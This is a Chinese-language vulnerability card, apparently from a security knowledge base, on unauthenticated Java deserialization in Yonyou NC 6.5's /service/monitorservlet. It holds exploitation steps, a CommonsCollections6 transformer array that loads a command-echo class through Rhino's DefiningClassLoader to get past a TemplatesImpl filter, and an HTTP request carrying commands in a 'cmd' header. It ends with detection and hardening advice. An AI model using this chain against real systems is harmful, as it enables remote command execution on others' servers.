---
id: web-java-deser-yonyou-nc-monitorservlet-defineclass-echo
title: 用友 NC6.5 /service/monitorservlet 反序列化：TemplatesImpl 被过滤时用 Rhino DefiningClassLoader 加载回显类
type: scenario
domain: web
path: web/java/deserialization
technique: java-native-deserialization-defineclass-echo-bypass
tags:
- java
- deserialization
- yonyou
- nc
- monitorservlet
- readobject
- commonscollections
- defineclass
- rhino
- echo
cve: []
severity: critical
confidence: high
status: verified
affected_versions: 用友 NC v6.5
created: '2026-11-20'
updated: '2026-11-20'
verification:
  verified_by: verifier-V978
  verified_at: '2026-11-20T22:08:29+08:00'
  notes: 已对照原文及截图核对：monitorservlet源码filterIp分支readObject、DefiningClassLoader全类名与transformer数组均一致；cmd头whoami回显osword06d2\osword与截图一致；原文未贴回显类源码与完整gist，卡内已注明边界；版本按原文标题保留用友NC v6.5
url: /docs/web/java/deserialization/web-java-deser-yonyou-nc-monitorservlet-defineclass-echo/
draft: false
kb_aliases:
- 用友 NC monitorservlet 反序列化
- /service/monitorservlet readObject
- 用友 NC6.5 反序列化回显绕过
- DefiningClassLoader 回显
---

## 一句话结论

用友 NC v6.5 的 `/service/monitorservlet` 在 `invoke()` 中直接把请求体交给 `ObjectInputStream.readObject()`；由于默认安装启用了 JDK security 对 `TemplatesImpl` 的过滤，网上常见的“CC 链 + TemplatesImpl 装回显类”无法触发，改用 classpath 中 Rhino 的 `org.mozilla.javascript.DefiningClassLoader#defineClass` 在 CC6 反射链中加载回显类并调用其 `main`，即可绕过过滤并在 HTTP 响应中回显命令结果（原文以 `cmd: whoami` 回显 `osword06d2\osword` 验证）。

## 原理

- **未鉴权反序列化入口**：`/service/monitorservlet` 的 `invoke(HttpServletRequest, HttpServletResponse)` 先取 `getRemoteIp(req)` 并记日志，随后在 `if (!this.filterIp(ip))` 分支内执行 `new ObjectInputStream(req.getInputStream())` 并 `input.readObject()`；请求体完全由客户端控制，没有类型校验或类白名单。原文测试环境从外部 IP 直接 POST 即进入反序列化分支。
- **常规回显为何失败**：主流 CC 回显方案把回显类字节码塞进 `TemplatesImpl._bytecodes`，靠其 `newTransformer`/`getOutputProperties` 触发加载。原文指出默认安装的用友 NC 开启了 JDK security 过滤 `TemplatesImpl`，序列化流中出现该类即被拦截，导致现成 CC 回显打不通。
- **绕过思路**：`TemplatesImpl` 只是众多 `defineClass` 封装之一；只要目标 classpath 上存在任何带公开 `defineClass(String, byte[])` 的 `ClassLoader` 子类，就能在反序列化链中反射调用它，把攻击者字节码定义成类并执行。原文确认 classpath 中存在 Rhino 的 `org.mozilla.javascript.DefiningClassLoader`，它实现了 `defineClass`，且作为正常业务依赖不在过滤名单中，因此可以替代 `TemplatesImpl`。
- **链如何组织**：沿用 CommonsCollections6（HashSet→TiedMapEntry→LazyMap→ChainedTransformer→InvokerTransformer）的任意方法调用能力，把 transformer 数组换成：`ConstantTransformer(DefiningClassLoader.class)` → `getDeclaredConstructor`/`newInstance` 得到加载器实例 → `defineClass("<类名>", byte[])` 定义回显类 → `getMethod("main", String[].class)` → `invoke(null, new Object[]{null})`。回显类的字节码只是作为方法参数出现在序列化流里，过滤规则针对的是类名/对象类型，不检查参数字节内容，因而未被拦截。
- **回显**：回显类在 `main` 中取当前请求的 `cmd` 头并执行命令，再把进程输出写回当前 `HttpServletResponse`（原文截图请求头为 `cmd: whoami`，响应体为 `osword06d2\osword`）；原文未贴出回显类源码，只给出 payload gist。

## 触发条件

- 目标为用友 NC v6.5，`/service/monitorservlet` 可达且攻击者源 IP 使 `filterIp(ip)` 返回 false（原文环境直接可利用）；
- classpath 同时存在 `commons-collections`（CC6 链）与 Rhino（`org.mozilla.javascript.DefiningClassLoader`）；
- 目标启用了 JDK security/类过滤拦截 `TemplatesImpl`（这正是需要本绕过手法的前提）；
- 反序列化发生在 HTTP 请求线程内，回显类可从线程上下文取得 request/response。

## 利用步骤

1. 编译回显类：`main` 中读取当前请求的 `cmd` 请求头，`Runtime.exec`/`ProcessBuilder` 执行后将输出写入当前响应；用原文的 `ClassLoaderMain` 把编译好的 `.class` 读成 `byte[]`（打印为逗号分隔的字节数组）。
2. 构造 CC6 链，替换 `transformers` 数组为下列内容（`bs` 为上一步字节数组，类名可自定义）。
3. 序列化 payload；向 `/service/monitorservlet` POST 原始二进制体（`Content-Type` 任意，建议 `application/octet-stream`），同时带上 `cmd: <命令>` 请求头。
4. 观察响应体中的命令输出；若失败，先确认 `filterIp` 分支与 Rhino/CC 依赖是否存在。

## PoC

原文 transformer 数组（嵌入 CC6，`DefiningClassLoader` 为 `org.mozilla.javascript.DefiningClassLoader`）：

```java
final Transformer[] transformers = new Transformer[] {
    new ConstantTransformer(DefiningClassLoader.class),
    new InvokerTransformer("getDeclaredConstructor", new Class[]{Class[].class}, new Object[]{new Class[0]}),
    new InvokerTransformer("newInstance", new Class[]{Object[].class}, new Object[]{new Object[0]}),
    new InvokerTransformer("defineClass",
        new Class[]{String.class, byte[].class}, new Object[]{"com.osword.defineclass.dfs", bs}),
    new InvokerTransformer("getMethod", new Class[]{String.class, Class[].class}, new Object[]{"main", new Class[]{String[].class}}),
    new InvokerTransformer("invoke", new Class[]{Object.class, Object[].class}, new Object[]{null, new Object[]{null}}),
    new ConstantTransformer(new HashSet())
};
```

完整 payload 生成脚本见原文引用的 gist（未随文提供源码，未在本卡复现）。

```http
POST /service/monitorservlet HTTP/1.1
Host: <target>:8877
cmd: whoami
Content-Type: application/octet-stream

<Java 原生序列化流>
```

响应体即命令输出（原文验证为 `osword06d2\osword`，HTTP 200）。

## 变体与关联

- **入口关联**：[[web-java-deser-yonyou-nc-usersynchronizationservlet]] 是用友 NC6.5 另一条 `readObject` 入口（`UserSynchronizationServlet`，经 `/~uapim` 路由）；[[web-java-deserialization-jndi-ufida-sprmonitorservlet]] 是用友 BIP 的 `sprmonitorservlet`（JNDI 方向），与本卡的 `/service/monitorservlet` 不是同一路径。
- **加载器变体**：定义回显类时可不限于 Rhino `DefiningClassLoader`，classpath 上任何公开 `defineClass` 的加载器均可（详见 [[web-java-classloader-deser-templatesimpl-filter-defineclass-echo]]）；若目标未过滤 `TemplatesImpl`，可直接沿用常规 CC+`TemplatesImpl` 回显。
- **链变体**：CC1/CC3/CC5/CC7 等能提供任意方法调用的链都可承载同一 tail；无回显需求时可退回 `Runtime.exec` + DNSLog/反连。
- 原文仅说明 `filterIp` 返回 false 时进入反序列化，未给出其实现细节，实际环境需自行确认来源 IP 条件。

## 检测与防御

- 检测：对 `/service/monitorservlet` 的 POST 请求体检查 Java 序列化魔数 `AC ED 00 05` 及 `HashSet`、`TiedMapEntry`、`InvokerTransformer`、`ChainedTransformer` 等 gadget 类名；关注流中出现 `org.mozilla.javascript.DefiningClassLoader`、`defineClass` 字符串与异常大的字节数组；监控 `ClassLoader.defineClass` 调用栈是否来自反序列化路径。
- 修复：升级/打用友官方补丁；对 `readObject` 设置 `ObjectInputFilter` 类白名单（同时覆盖 `DefiningClassLoader` 等 defineClass 入口，而非只拦 `TemplatesImpl`）；`/service/monitorservlet` 增加认证与来源限制。
- 加固：移除不必要的 Rhino/commons-collections 依赖；WAF 拦截 `/service/monitorservlet` 的二进制 POST；限制服务器出网并监控异常命令执行。
